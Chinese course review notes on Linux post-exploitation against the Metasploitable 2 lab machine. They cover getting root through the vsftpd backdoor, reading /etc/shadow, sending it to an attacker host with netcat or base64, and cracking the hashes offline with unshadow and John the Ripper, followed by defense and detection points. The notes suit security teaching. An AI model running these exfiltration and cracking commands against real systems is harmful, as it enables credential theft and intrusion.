---
title: Linux 凭据提取与离线破解（passwd + shadow + unshadow + John）
published: 2026-12-04
tags:
  - 上课
category: 渗透测试
---

**Linux 凭据提取与离线破解（passwd + shadow + unshadow + John）复习笔记**

**一句话记忆**：拿到 Linux 主机的 root shell 后，`cat /etc/passwd` 和 `cat /etc/shadow` 把两个文件带回本地，用 `unshadow passwd shadow > unshadowed.txt` 合并成 John 能直接识别的格式，再 `john --wordlist=rockyou.txt unshadowed.txt` 跑字典，最后 `john --show` 看明文——本质是**离线哈希破解**，不是“解密”，而是“猜中即匹配”。


### 一、档案速查（考试/实验通用）

| 项目 | 内容 |
|---|---|
| **目标文件** | `/etc/passwd`（用户信息，全局可读）、`/etc/shadow`（密码哈希，默认 `root:shadow 640`） |
| **合并工具** | `unshadow`（John the Ripper 自带） |
| **破解工具** | **John the Ripper**（简称 John / JtR） |
| **核心命令** | `unshadow passwd shadow > unshadowed.txt` → `john --wordlist=<字典> unshadowed.txt` → `john --show unshadowed.txt` |
| **破解本质** | **离线字典/规则/暴力猜测**，对每个候选口令计算哈希并与 shadow 中的哈希比对，**不是可逆解密** |
| **常见哈希格式** | `$1$`=MD5、`$5$`=SHA-256、`$6$`=SHA-512、`$y$`=yescrypt、无前缀=DES（很老） |
| **典型前提** | 已通过某个漏洞获得 **root**（如 vsftpd 2.3.4 后门、Samba usermap_script 等），否则普通用户读不了 shadow |
| **实验靶机** | Metasploitable 2 等（vsftpd 后门直接给 root，最适合练这条链） |


### 二、原理：passwd 与 shadow 到底存了什么

**`/etc/passwd` 每行格式**（7 个字段，冒号分隔）：

```
用户名:密码占位:x:UID:GID:描述:家目录:登录Shell
```

现代系统中第二个字段通常是 **`x`**，表示“真正的密码哈希在 shadow 里”。早期系统曾把哈希直接放在这里，后来为了安全拆分了出去。

**`/etc/shadow` 每行格式**（9 个字段）：

```
用户名:密码哈希:最后修改天数:最小间隔:最大间隔:警告天数:不活动天数:过期天数:保留字段
```

关键就是**第二个字段**，例如：

```
$6$rounds=5000$salt$hash...
```

- `$6$` 表示 **SHA-512**，`$5$` 表示 SHA-256，`$1$` 表示 MD5，`$y$` 表示 yescrypt。
- 中间是 **salt**，后面是哈希值。**同一个口令在不同 salt 下哈希完全不同**，所以不能靠“哈希表反查”，只能对每个用户单独猜。

**为什么需要 `unshadow`**：John 虽然也能直接读 shadow，但 `unshadow` 把 passwd 的用户名/UID/家目录/Shell 与 shadow 的哈希**合并成一条完整的“传统 passwd 格式”行**，让 John 能同时拿到用户名和哈希，输出更清晰，也避免格式识别上的麻烦。命令本质是：

```bash
unshadow /etc/passwd /etc/shadow > unshadowed.txt
```

生成的 `unshadowed.txt` 每行形如：

```
root:$6$xxxx...:0:0:root:/root:/bin/bash
```

John 读取后会对每个用户独立进行**字典/规则/增量**猜测。


### 三、完整实战链（从拿 shell 到出明文）

以下以 **Metasploitable 2 + vsftpd 2.3.4 后门** 为例，这是最顺的一条链：后门直接给 **root shell**，无需再提权。

**Step 1：获得 root shell**

按前面 vsftpd 笔记的流程，通过 `exploit/unix/ftp/vsftpd_234_backdoor` 或手动 `USER anything:)` + `nc <IP> 6200` 拿到 root shell。验证：

```bash
whoami
# root
id
# uid=0(root) gid=0(root)
```

**Step 2：读取两个文件**

```bash
cat /etc/passwd
cat /etc/shadow
```

如果 shell 交互不便，可以直接把内容重定向到临时文件，或分段读取。

**Step 3：把文件带回本地**

**方式 A：Meterpreter 会话（如果有）**

```bash
download /etc/passwd /tmp/passwd
download /etc/shadow /tmp/shadow
```

**方式 B：普通 shell + nc**

靶机上：

```bash
nc <攻击机IP> 4444 < /etc/passwd
nc <攻击机IP> 4444 < /etc/shadow
```

攻击机上先监听并分别保存：

```bash
nc -lvnp 4444 > passwd
nc -lvnp 4444 > shadow
```

**方式 C：base64 复制粘贴**（文件不大时最省事）

```bash
base64 /etc/passwd
base64 /etc/shadow
```

本地解码：

```bash
echo '<粘贴的base64>' | base64 -d > passwd
```

**Step 4：合并**

```bash
unshadow passwd shadow > unshadowed.txt
cat unshadowed.txt
```

确认每行都有用户名和 `$x$...` 哈希。

**Step 5：John 破解**

先确认字典存在（Kali 自带 rockyou）：

```bash
ls /usr/share/wordlists/rockyou.txt
# 若为 rockyou.txt.gz，先 gunzip
```

跑字典：

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt unshadowed.txt
```

常用增强参数：

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt --rules unshadowed.txt
# --rules 在字典词基础上做变形（大小写、加数字、加符号等）
```

如果字典跑完没出，可以接**增量模式**（暴力/智能组合，耗时长）：

```bash
john --incremental unshadowed.txt
```

**Step 6：查看结果**

```bash
john --show unshadowed.txt
```

输出形如：

```
root:toor:0:0:root:/root:/bin/bash
msfadmin:msfadmin:1000:1000:msfadmin,,,:/home/msfadmin:/bin/bash
```

冒号分隔的第二段就是**破解出的明文口令**。


### 四、John 的三种模式（选择题/简答题高频）

| 模式 | 命令 | 原理 | 适用场景 |
|---|---|---|---|
| **单模式（Single）** | `john unshadowed.txt`（默认会先跑） | 用用户名、家目录、GECOS 等信息生成候选口令 | 用户口令与用户名相关时极快 |
| **字典模式（Wordlist）** | `john --wordlist=xxx.txt ...` | 逐条尝试字典中的口令 | **最常用**，rockyou 是标配 |
| **增量模式（Incremental）** | `john --incremental ...` | 按字符集和长度智能暴力枚举 | 字典失败后的兜底，耗时长 |

**注意**：直接 `john unshadowed.txt` 不指定 `--wordlist` 时，John 会先跑**单模式**，再跑**增量模式**，不一定用你期望的字典。考试/实验里**显式写 `--wordlist`** 更稳妥。


### 五、易错点与排错（期末最爱考）

**1. 直接 `john /etc/shadow` 行不行？**
可以，但 John 需要正确识别格式；用 `unshadow` 合并后更规范，输出也带用户名，**推荐始终先 unshadow**。

**2. `unshadow` 报错“No password file specified”？**
参数顺序是 `unshadow <passwd> <shadow>`，两个文件都要给，且路径正确。

**3. 破解出来是空/没有结果？**
- 先 `john --show unshadowed.txt` 看是否已经破解过（John 会记录在 `~/.john/john.pot`）。
- 想重新破解，删除 `~/.john/john.pot` 或加 `--pot=新文件`。
- 字典路径写错、rockyou 还是 `.gz` 没解压，都会导致“跑得很快但没结果”。

**4. 哈希格式识别失败？**
可显式指定格式，例如：

```bash
john --format=sha512crypt unshadowed.txt
john --format=md5crypt unshadowed.txt
```

用 `john --list=formats` 查看支持的格式名。

**5. 普通用户读不了 shadow？**
`/etc/shadow` 默认 `640 root:shadow`，**没有 root 或 shadow 组权限读不到**。所以这条链的前提是**已经拿到 root**（或通过备份文件、配置错误等途径读到 shadow）。如果只是普通 shell，先提权。

**6. 破解很慢？**
哈希算法越强越慢（SHA-512 > SHA-256 > MD5 > DES），CPU 破解尤其慢。可换 **GPU（hashcat）**，或先用 `--rules` 提高字典命中率，而不是一上来就 `--incremental`。

**7. 破解出密码 ≠ 拿到系统权限**
如果已经 root，破解主要用于**横向移动**（密码复用）、**取证**或**报告展示**；不要本末倒置。


### 六、防御与检测（答题要点）

**1. 权限与文件保护**
- 确保 `/etc/shadow` 为 `640 root:shadow`，`/etc/passwd` 为 `644 root:root`。
- 定期审计 shadow 的访问权限和异常读取。

**2. 口令强度**
- 强制长口令、禁用弱口令字典中的常见词；`pam_pwquality` / `pam_cracklib` 配置最小长度和复杂度。
- 定期用 John/hashcat 对自家 shadow 做**离线审计**（在受控环境），提前发现弱口令。

**3. 减少攻击面**
- 禁用不必要的账户和默认口令账户（如 `msfadmin:msfadmin` 这种实验靶机典型弱口令）。
- 关闭不必要的网络服务（vsftpd、Samba 等），从源头减少拿到 root 的路径。

**4. 多因素与监控**
- 对 SSH 等远程登录启用 **MFA**，即使口令被破解也多一层阻断。
- 监控 `/etc/shadow` 的异常访问、异常 `unshadow`/`john` 进程（攻击者也可能在目标机上直接跑）。


### 七、与前五个漏洞的关系（复习串联）

这条链通常**不是独立漏洞**，而是**后渗透阶段**：

| 阶段 | 典型动作 | 对应前面笔记 |
|---|---|---|
| **初始入侵** | 打 Samba / vsftpd / MS08-067 / MS17-010 / MS11-003 | 前五个漏洞 |
| **获得权限** | vsftpd 后门直接 root；MS17-010 直接 SYSTEM | — |
| **凭据提取** | `cat /etc/passwd` + `cat /etc/shadow` | **本篇** |
| **离线破解** | `unshadow` + `john` | **本篇** |
| **横向移动** | 用破解出的口令尝试 SSH/其他主机 | 后续 |

**注意**：Windows 目标没有 `/etc/passwd` 和 `/etc/shadow`，对应的是 **SAM 数据库**（`hashdump` / `secretsdump`），工具链不同（John 的 `--format=nt`、hashcat 的 `-m 1000`）。考试中如果问“这套流程适用于什么系统”，答案明确是 **Linux/Unix**。


### 八、考前速记卡片

> **Linux 凭据链 = 拿 root → 读 passwd + shadow → unshadow 合并 → john 字典破解 → --show 看明文。**
>
> - 文件：`/etc/passwd`（用户信息）、`/etc/shadow`（哈希，`640 root:shadow`）
> - 合并：**`unshadow passwd shadow > unshadowed.txt`**
> - 破解：**`john --wordlist=/usr/share/wordlists/rockyou.txt unshadowed.txt`**
> - 增强：`--rules`；兜底：`--incremental`；查看：**`john --show unshadowed.txt`**
> - 模式：**单模式 / 字典模式 / 增量模式**
> - 哈希：`$1$`=MD5、`$5$`=SHA-256、`$6$`=SHA-512、`$y$`=yescrypt
> - 本质：**离线猜测比对，不是解密**；salt 使每个用户哈希独立
> - 前提：**已获得 root**（否则读不了 shadow）
> - 易错：字典路径/`.gz` 未解压、`john.pot` 已记录、格式识别失败、普通用户读 shadow 被拒
> - 适用：**Linux/Unix**；Windows 对应 **SAM + hashdump**，不要混用。